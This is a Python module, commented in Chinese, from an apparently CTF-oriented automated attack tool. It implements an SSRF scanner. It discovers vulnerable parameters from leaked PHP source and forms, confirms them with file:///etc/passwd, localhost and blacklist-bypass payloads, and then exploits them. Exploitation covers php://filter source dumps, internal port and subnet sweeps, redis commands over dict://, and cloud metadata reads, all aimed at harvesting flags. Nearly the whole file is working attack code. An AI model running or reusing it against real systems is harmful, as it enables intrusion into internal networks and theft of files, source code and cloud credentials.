# -*- coding: utf-8 -*-
"""模块: SSRF (SsrfScanner)。

发现 → 判定 → 深挖三段:
  发现(输入面优先级): ① 泄露源码里的服务端外连 sink
        (file_get_contents/curl/CURLOPT_URL 直吃 $_GET/$_POST 参数) 最准;
        ② 页面表单/链接里名字像 url 的参数(SSRF_PARAM_NAMES 字典)。
  判定(四通道, 每通道都有防误报对侧证据):
        ① 错误签名通道: 闭端口 URL → 响应出现服务端外连失败签名
           (Connection refused 等) 且与良性值基线不同——页面自己常驻
           错误文案的静态诱饵被基线比对挡住。
        ② file:// 通道: file:///etc/passwd → root:x:0:0 系统文件标记。
        ③ 内网 http 通道: http://127.0.0.1:{目标自身端口}/ → 内网服务
           指纹(redis/nginx 默认页) 且标记不在基线里。
        ④ 绕过通道: ① 的响应带拦截词(且异于基线=点被黑/白名单拦) →
           @ 形态(userinfo 白名单绕过) → 127.0.0.1 等价写法族续试①。
  深挖(仅对已确认点): file:// 矩阵 + php://filter 读源码 + 内网端口矩阵
        (开放口补探 /flag) + dict:// 打 redis + 云 metadata + C 段内网
        主机矩阵(响应/源码里挖到的内网 URL 优先, 无线索打静态网关段)。

产出: finding(kind=ssrf/ssrf-internal/ssrf-bypass, 按点去重) + flag 经
ctx.feed/add_flag。
"""

from __future__ import annotations

import os
import re
from typing import Dict, List, Optional, Tuple
from urllib.parse import urlparse

import requests

from ..ctx import Ctx
from ..events import Verdict, point_match
from ..flags import b64_decode_blobs, find_flags
from ..htmlparse import discover_params_all, parse_forms
from ..wordlists import (FLAG_PATHS, PHP_FILTERS, SSRF_AT_BYPASS,
                         SSRF_FETCH_ERRORS, SSRF_INTRANET_BASES,
                         SSRF_INTRANET_HOSTS, SSRF_INTERNAL_MARKERS,
                         SSRF_LOCAL_ALIASES, SSRF_METADATA, SSRF_PARAM_NAMES,
                         SSRF_PORTS)

FETCH_ERROR_RE = re.compile(
    "|".join(re.escape(e) for e in SSRF_FETCH_ERRORS), re.I)
INTERNAL_MARKER_RE = re.compile(
    "|".join(re.escape(m) for m in SSRF_INTERNAL_MARKERS), re.I)

# 泄露源码里的服务端外连 sink —— 三种形态(经 source_ssrf_params 汇聚):
# A. sink 直吞超全局: file_get_contents($_GET['pic'])
SRC_SINK_DIRECT_RE = re.compile(
    r"""(?:file_get_contents|readfile|fopen|get_headers|simplexml_load_file|
           fsockopen|md5_file|hash_file|copy|rename|unlink|include|require|
           DOMDocument::load)\s*\(\s*@?\s*\$_(GET|POST|REQUEST|COOKIE)
       \s*\[\s*["']([A-Za-z_]\w{0,30})["']""", re.X)
# B. 超全局先赋值给变量: $pic = $_GET['pic']; → 后由 sink 变量消费
SRC_ASSIGN_RE = re.compile(
    r"""\$(\w+)\s*=\s*\$_(GET|POST|REQUEST|COOKIE)
       \s*\[\s*["']([A-Za-z_]\w{0,30})["']""", re.X)
SRC_SINK_VAR_RE = re.compile(
    r"""(?:file_get_contents|readfile|fopen|get_headers|simplexml_load_file|
           fsockopen|md5_file|hash_file|copy|rename|unlink|include|require|
           DOMDocument::load)\s*\(\s*@?\s*\$(\w+)""", re.X)
# C. curl 通道: CURLOPT_URL 的值直吞超全局或经变量转一手
CURLOPT_URL_RE = re.compile(
    r"""CURLOPT_URL\s*,\s*[^;)]{0,80}\$_(?:GET|POST|REQUEST)
        \s*\[\s*["']([A-Za-z_]\w{0,30})["']""", re.X)
CURLOPT_URL_VAR_RE = re.compile(r"CURLOPT_URL\s*,\s*\$(\w+)")
# 疑似被黑名单拦截的响应词(触发绕过支线)
BLOCK_HINT_RE = re.compile(
    r"forbidden|not\s+allowed|black|illegal| hacker |非法|不允许|禁止|拦截", re.I)
# 响应/源码里的内网 URL(私有段 IP): 题面常直接泄内网地址, 是最高信号的内网目标
INTRANET_URL_RE = re.compile(
    r"""https?://(?:192\.168|172\.(?:1[6-9]|2\d|3[01])|10)\.\d{1,3}\.\d{1,3}
        (?::\d{1,5})?(?:/[^\s"'<>\\]*)?""", re.X)

Cand = Tuple[str, str, str, Dict[str, str]]   # (endpoint, param, method, fields)


def fetch_error_of(text: str) -> str:
    """响应里的首个服务端外连失败签名, 无则空串(纯函数, 单测锚点)。"""
    m = FETCH_ERROR_RE.search(text or "")
    return m.group(0).strip() if m else ""


def internal_marker_of(text: str) -> str:
    """响应里的首个内网内容标记, 无则空串(纯函数, 单测锚点)。"""
    m = INTERNAL_MARKER_RE.search(text or "")
    return m.group(0).strip() if m else ""


def source_ssrf_params(body: str) -> List[Tuple[str, str]]:
    """泄露源码 → (method 组, 参数名) 候选, method 组 ∈ GET/POST/BOTH
    (BOTH=来源不明确, GET/POST 各试一遍)。三形态: sink 直吞超全局 /
    超全局赋值给变量后进 sink / curl 的 CURLOPT_URL(纯函数, 单测锚点)。"""
    varmap = {var: (src, param) for var, src, param
              in SRC_ASSIGN_RE.findall(body)}

    def norm(src: str) -> str:
        return src if src in ("GET", "POST") else "BOTH"

    out: List[Tuple[str, str]] = []
    for src, param in SRC_SINK_DIRECT_RE.findall(body):
        out.append((norm(src), param))
    for v in SRC_SINK_VAR_RE.findall(body):
        if v in varmap:
            out.append((norm(varmap[v][0]), varmap[v][1]))
    for p in CURLOPT_URL_RE.findall(body):
        out.append(("BOTH", p))
    for v in CURLOPT_URL_VAR_RE.findall(body):
        if v in varmap:
            out.append(("BOTH", varmap[v][1]))
    seen = set()
    res = []
    for m, p in out:
        if (m, p) not in seen:
            seen.add((m, p))
            res.append((m, p))
    return res


class SsrfScanner:
    name = "ssrf"
    label = "SSRF"

    def __init__(self, ctx: Ctx):
        self.ctx = ctx
        self.log = ctx.log
        self.cfg = ctx.cfg
        self._hints: List[str] = []    # 挖到的内网 URL(去重, 封顶)
        self._seg_done = False         # 静态 C 段矩阵每扫描只打一次

    def run(self) -> None:
        self.deep(None)

    # ---------- v2 probe: 轻量通道判定 ----------

    def probe(self) -> List[Verdict]:
        """每候选 ≤4 发(基线+三通道各一发): 出一条 alive 即值得 deep。"""
        verdicts: List[Verdict] = []
        for cand in self._candidates()[:6]:
            if self.ctx.stopped or self.ctx.http.cancel_event.is_set():
                break
            alive, channel, ev = self._confirm(cand)
            endpoint, param, method, _ = cand
            verdicts.append(Verdict(
                self.name, f"{method} {endpoint} {param}", channel,
                alive, ev,
                "" if alive else "三通道未确认; 泄露源码 sink 面是 deep 的另一输入"))
        return verdicts

    # ---------- 深挖 ----------

    def deep(self, points: Optional[List[str]] = None) -> None:
        cands = self._candidates()
        if points:
            cands = [c for c in cands if any(
                point_match([p], f"{c[2]} {c[0]} {c[1]}") for p in points)]
            self.log.info(f"SSRF 定点过滤: 剩 {len(cands)} 候选")
        # 泄露源码里的内网 URL 先进收割表(题面注释常直接写 flag 机地址)
        for body in self.ctx.sources.values():
            self._note_hints(body)
        for cand in cands[:12]:
            if self.ctx.stopped:
                return
            endpoint, param, method, fields = cand
            alive, channel, ev = self._confirm(cand)
            if not alive:
                continue
            if channel == "bypass":
                self.ctx.add_finding(
                    self.label, "ssrf-bypass",
                    f"SSRF 黑/白名单绕过成功: {method} {endpoint} 参数 {param}",
                    payload=ev, key=f"ssrf:bypass:{endpoint}:{param}:{method}")
            if self.ctx.add_finding(
                    self.label, "ssrf",
                    f"SSRF 注入点确认({channel}): {method} {endpoint} 参数 {param}",
                    payload=ev, key=f"ssrf:{endpoint}:{param}:{method}"):
                self.log.ok(f"SSRF 确认 [{channel}] {method} {endpoint} {param}")
            self._expand(endpoint, param, method, fields)
            if self.ctx.stopped:
                return

    def _expand(self, endpoint: str, param: str, method: str,
                fields: Dict[str, str]) -> None:
        """已确认点上的载荷矩阵: file:// → php://filter → 内网端口 → dict →
        metadata → 等价写法绕过。全部响应过 ctx.feed 吃 flag。"""
        # file:// 矩阵: FLAG_PATHS 直读(passwd 已在判定段发过, 不重发)
        for p in FLAG_PATHS:
            if self.ctx.stopped:
                return
            r = self._send(endpoint, method, param, "file://" + p, fields)
            if r is not None:
                self.ctx.feed(r.text or "", f"ssrf file://{p}")
        # php://filter: 读 .php 源码(SSRF 靶最常见的 flag 藏身处);
        # 回显是 base64 块, 解码后找 flag(与 xxe 的 filter 通道同法)
        for t in ("index.php", "flag.php", "config.php"):
            for tpl in PHP_FILTERS:
                if self.ctx.stopped:
                    return
                r = self._send(endpoint, method, param, tpl.format(t=t), fields)
                if r is None:
                    continue
                text = r.text or ""
                self.ctx.feed(text, f"ssrf filter {t}")
                for chunk in b64_decode_blobs(text):
                    for f in find_flags(chunk, self.cfg.flag_policy):
                        self.ctx.add_flag(
                            f, f"SSRF php://filter 读 {t} @ {endpoint}")
        # 内网端口矩阵: 错误签名=关, 无签名+有内容=开放; 开放口补探 /flag
        # (flag 挂在内网服务子路径的题, 根路径只有索引页)
        open_like: List[int] = []
        for port in SSRF_PORTS:
            if self.ctx.stopped:
                return
            r = self._send(endpoint, method, param,
                           f"http://127.0.0.1:{port}/", fields)
            if r is None:
                continue
            text = r.text or ""
            self.ctx.feed(text, f"ssrf 127.0.0.1:{port}")
            err, mark = fetch_error_of(text), internal_marker_of(text)
            if mark:
                self.ctx.add_finding(
                    self.label, "ssrf-internal",
                    f"内网服务存活: 127.0.0.1:{port} ({mark})",
                    payload=f"{param}=http://127.0.0.1:{port}/",
                    evidence=text.strip()[:160],
                    key=f"ssrf:port:{port}")
            elif not err and text.strip():
                self.log.detail(f"端口 {port} 无拒绝签名(可能开放): "
                                f"{text.strip()[:100]}")
                open_like.append(port)
        for port in open_like[:4]:    # 前 4 个开放口补子路径, 控预算
            for fp in ("/flag", "/flag.txt"):
                if self.ctx.stopped:
                    return
                r = self._send(endpoint, method, param,
                               f"http://127.0.0.1:{port}{fp}", fields)
                if r is not None:
                    self.ctx.feed(r.text or "", f"ssrf 127.0.0.1:{port}{fp}")
        # dict:// 打 redis: info 指纹 + KEYS 兜底
        for d in ("dict://127.0.0.1:6379/info",
                  "dict://127.0.0.1:6379/KEYS%20*"):
            if self.ctx.stopped:
                return
            r = self._send(endpoint, method, param, d, fields)
            if r is not None:
                text = r.text or ""
                self.ctx.feed(text, f"ssrf {d}")
                m = internal_marker_of(text)
                if m:
                    self.ctx.add_finding(
                        self.label, "ssrf-internal",
                        f"内网 redis 存活(dict://): {m}",
                        payload=f"{param}={d}", evidence=text.strip()[:160],
                        key="ssrf:dict:6379")
        # 云 metadata 兜底
        for m in SSRF_METADATA:
            if self.ctx.stopped:
                return
            r = self._send(endpoint, method, param, m, fields)
            if r is not None:
                self.ctx.feed(r.text or "", f"ssrf metadata {m}")
        # C 段内网主机矩阵(绕过/等价写法的判定已收进 _confirm 通道④)
        self._fire_intranet(endpoint, method, param, fields)

    def _fire_intranet(self, endpoint: str, method: str, param: str,
                       fields: Dict[str, str]) -> None:
        """内网主机矩阵: 挖到的内网 URL 优先(题面泄的地址带路径, 一发即中),
        无线索才打静态网关段(172.16/172.17/192.168/10 的 .1~.5, 每扫描一次)。"""
        targets = list(self._hints)[:6]
        if not self._seg_done:
            self._seg_done = True
            targets += [f"http://{b}{h}/" for b in SSRF_INTRANET_BASES
                        for h in SSRF_INTRANET_HOSTS]
        if not targets:
            return
        self.log.info(f"内网主机矩阵: {len(targets)} 目标"
                      f"(泄露 {min(len(self._hints), 6)} + 静态段"
                      f" {len(targets) - min(len(self._hints), 6)})")
        for u in targets:
            if self.ctx.stopped:
                return
            r = self._send(endpoint, method, param, u, fields)
            if r is None:
                continue
            text = r.text or ""
            self.ctx.feed(text, f"ssrf intranet {u}")
            if BLOCK_HINT_RE.search(text):
                continue
            m = internal_marker_of(text)
            if m:
                self.ctx.add_finding(
                    self.label, "ssrf-internal",
                    f"内网主机存活: {u} ({m})",
                    payload=f"{param}={u}", evidence=text.strip()[:160],
                    key=f"ssrf:intranet:{u}")

    def _note_hints(self, text: str) -> None:
        """从响应/源码里抠私有段内网 URL 进收割表(去重封顶 40)。"""
        for u in INTRANET_URL_RE.findall(text or ""):
            u = u.rstrip(".,);'")
            if u not in self._hints:
                if len(self._hints) >= 40:
                    return
                self._hints.append(u)

    # ---------- 判定(三通道, probe/deep 共用) ----------

    def _confirm(self, cand: Cand) -> Tuple[bool, str, str]:
        """返回 (alive, channel, evidence)。基线=良性非 URL 值的响应,
        错误签名/内网标记通道都要求与基线有差异, 挡静态诱饵页;
        ①响应带拦截词且异于基线 = 点存在但被黑名单拦 → ④ 等价写法续命。"""
        endpoint, param, method, fields = cand
        base_r = self._send(endpoint, method, param, "oneshot-base", fields)
        base_text = (base_r.text if base_r is not None else "") or ""
        mark = "osrf" + os.urandom(3).hex()
        r1_text = ""
        # ① 错误签名通道: 闭端口(9 discard)必拒连
        r = self._send(endpoint, method, param,
                       f"http://127.0.0.1:9/{mark}", fields)
        if r is not None:
            text = r.text or ""
            r1_text = text
            self.ctx.feed(text, endpoint)
            err = fetch_error_of(text)
            if err and text != base_text:
                return True, "fetch-error", f"{param}=http://127.0.0.1:9/.. -> {err}"
        # ② file:// 通道
        r = self._send(endpoint, method, param, "file:///etc/passwd", fields)
        if r is not None:
            text = r.text or ""
            self.ctx.feed(text, endpoint)
            m = internal_marker_of(text)
            if m and m not in base_text:
                return True, "file", f"{param}=file:///etc/passwd -> {m}"
        # ③ 内网 http 通道: 站点自连(目标自身端口, 80 口靶机即 80)
        r = self._send(endpoint, method, param,
                       f"http://127.0.0.1:{self._self_port()}/", fields)
        if r is not None:
            text = r.text or ""
            self.ctx.feed(text, endpoint)
            m = internal_marker_of(text)
            if m and m not in base_text and text != base_text:
                return True, "intranet", \
                    f"{param}=http://127.0.0.1:{self._self_port()}/ -> {m}"
        # ④ 绕过通道: ① 的响应因载荷触发拦截词 → @ 形态(白名单域名校验)
        # → 127.0.0.1 等价写法族(字面量黑名单)逐个续试①的判定
        if r1_text and r1_text != base_text \
                and BLOCK_HINT_RE.search(r1_text):
            hosts = ["127.0.0.1"] + SSRF_LOCAL_ALIASES[1:6]
            seq = [t.format(m=mark) for t in SSRF_AT_BYPASS]
            seq += [f"http://{h}:9/{mark}" for h in hosts]
            for u in seq:
                r = self._send(endpoint, method, param, u, fields)
                if r is None:
                    continue
                text = r.text or ""
                self.ctx.feed(text, endpoint)
                err = fetch_error_of(text)
                if err and not BLOCK_HINT_RE.search(text):
                    return True, "bypass", f"{param}={u} -> {err}"
        return False, "", ""

    def _self_port(self) -> int:
        """目标自身端口: ③ 打它比盲打 80 准(靶机常跑 8080 之类)。"""
        p = urlparse(self.cfg.url)
        return p.port or (443 if p.scheme == "https" else 80)

    # ---------- 候选发现 ----------

    def _candidates(self) -> List[Cand]:
        """源码 sink 优先(带 method 精确), 表单/参数名字典次之。去重保序。"""
        out: List[Cand] = []
        seen = set()

        def add(endpoint: str, param: str, method: str,
                fields: Optional[Dict[str, str]] = None):
            key = (endpoint, param, method)
            if endpoint and param and key not in seen:
                seen.add(key)
                out.append((endpoint, param, method, fields or {}))

        # ① 泄露源码 sink
        for url, body in list(self.ctx.sources.items()):
            base = re.sub(r"\.(bak|swp|old|txt|src|save)$", ".php", url) \
                if url.endswith((".bak", ".swp", ".old", ".txt", ".src", ".save")) \
                else url
            for method_group, param in source_ssrf_params(body):
                for method in (("GET", "POST") if method_group == "BOTH"
                               else (method_group,)):
                    add(base, param, method)
        # ② 页面参数名字典: 首页(登录墙后的攻击面已由 auth 建会话覆盖)
        home = self.ctx.cached(self.cfg.url)
        text = (home.text if home is not None else "") or ""
        origin = "{0.scheme}://{0.netloc}".format(urlparse(self.cfg.url)) \
            if "://" in self.cfg.url else ""
        for name, page in discover_params_all(text, self.cfg.url):
            if name.lower() not in SSRF_PARAM_NAMES:
                continue
            base = page.split("?")[0]
            if origin and not base.startswith(origin):   # 外链 href 不打
                continue
            add(base, name, "GET")
        for form in parse_forms(text, self.cfg.url):
            for f in form.fields:
                if f.lower() in SSRF_PARAM_NAMES:
                    add(form.action or self.cfg.url, f, form.method or "POST",
                        dict(form.fields))
        if out:
            self.log.info(f"SSRF 候选 {len(out)} 个(源码 sink 优先)")
        return out

    # ---------- 发送 ----------

    def _send(self, url: str, method: str, param: str, value: str,
              fields: Dict[str, str]) -> Optional[requests.Response]:
        try:
            if method == "POST":
                data = dict(fields)
                data[param] = value
                r = self.ctx.post(url, data=data)
            else:
                params = dict(fields)
                params[param] = value
                r = self.ctx.get(url, params=params)
        except requests.RequestException:
            return None
        if r is not None:
            self._note_hints(r.text or "")   # 响应里泄的内网地址顺手收
        return r
